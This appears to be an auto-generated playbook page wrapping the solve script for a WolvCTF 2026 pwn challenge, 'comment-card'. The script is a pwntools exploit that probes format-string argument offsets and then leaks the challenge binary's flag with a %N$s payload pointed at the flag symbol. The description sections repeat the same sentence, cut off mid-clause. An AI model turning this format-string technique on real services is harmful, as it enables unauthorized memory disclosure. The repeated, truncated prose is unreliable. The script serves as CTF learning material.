# solution

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9843308A111412EB`
> Repository: WolvSec/WolvCTF-2026-Challenges-Public
> Original path: Pwn/comment-card/solution/solve.py
> Source: https://github.com/WolvSec/WolvCTF-2026-Challenges-Public/blob/e9527b7edfdb1bf93d1f9874d2d8a84be1b3de54/Pwn/comment-card/solution/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** WolvCTF 2026 Challenges Public
**Difficulty:** 

## Description

Find which positional argument reflects the start of our own input. Verified locally as slot 6, but probed dynamically here rather than hardcoded: this is one connection, costs nothing, and removes any risk if a toolchain or libc difference on the hosting side shifts it. Specifier goes first (padded to 8 bytes), pointer second, landing one slot further in. Specifier must precede the pointer bytes because any

## Concept

Find which positional argument reflects the start of our own input. Verified locally as slot 6, but probed dynamically here rather than hardcoded: this is one connection, costs nothing, and removes any risk if a toolchain or libc difference on the hosting side shifts it. Specifier goes first (padded to 8 bytes), pointer second, landing one slot further in. Specifier must precede the pointer bytes because any

## Objective

Use the documented solution script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- solution
- binary_exploitation

## Tools

pwntools

## Phases

### analysis: Review the documented script

Find which positional argument reflects the start of our own input. Verified locally as slot 6, but probed dynamically here rather than hardcoded: this is one connection, costs nothing, and removes any risk if a toolchain or libc difference on the hosting side shifts it. Specifier goes first (padded to 8 bytes), pointer second, landing one slot further in. Specifier must precede the pointer bytes because any

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solution

Run the documented solution script with challenge-specific values.

```python
from pwn import *

exe = context.binary = ELF('./chal')
io = remote('127.0.0.1', 1337)  # swap for real host:port once hosted

io.recvuntil(b'comment:')

# Find which positional argument reflects the start of our own input.
# Verified locally as slot 6, but probed dynamically here rather than
# hardcoded: this is one connection, costs nothing, and removes any
# risk if a toolchain or libc difference on the hosting side shifts it.
marker = b'A' * 8
probe = marker + b''.join(f'|{i}:%{i}$p'.encode() for i in range(1, 20))
io.sendline(probe)
out = io.recvall(timeout=3)

marker_hex = hex(u64(marker))
slot = None
for i in range(1, 20):
    tag = f'|{i}:'.encode()
    if tag in out:
        val = out.split(tag)[1].split(b'|')[0].split(b'\n')[0].strip()
        if val == marker_hex.encode():
            slot = i
            break
assert slot is not None, "couldn't find our marker in the probe output"
log.success(f"input starts at argument slot {slot}")

# Specifier goes first (padded to 8 bytes), pointer second, landing one
# slot further in. Specifier must precede the pointer bytes because any
# real address contains a null byte that would otherwise truncate the
# format-string scan before the specifier is ever read.
target_slot = slot + 1
flag_addr = exe.symbols['flag']

io2 = remote('127.0.0.1', 1337)
io2.recvuntil(b'comment:')
payload = f'%{target_slot}$s'.encode().ljust(8, b'A') + p64(flag_addr)
io2.sendline(payload)
result = io2.recvall(timeout=3)

flag = b'<REDACTED_FLAG>' + result.split(b'<REDACTED_FLAG>', 1)[1].split(b'\n', 1)[0]
print(flag.decode())
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `WolvSec/WolvCTF-2026-Challenges-Public`
- Path: `Pwn/comment-card/solution/solve.py`
- Commit: `e9527b7edfdb1bf93d1f9874d2d8a84be1b3de54`
- URL: https://github.com/WolvSec/WolvCTF-2026-Challenges-Public/blob/e9527b7edfdb1bf93d1f9874d2d8a84be1b3de54/Pwn/comment-card/solution/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
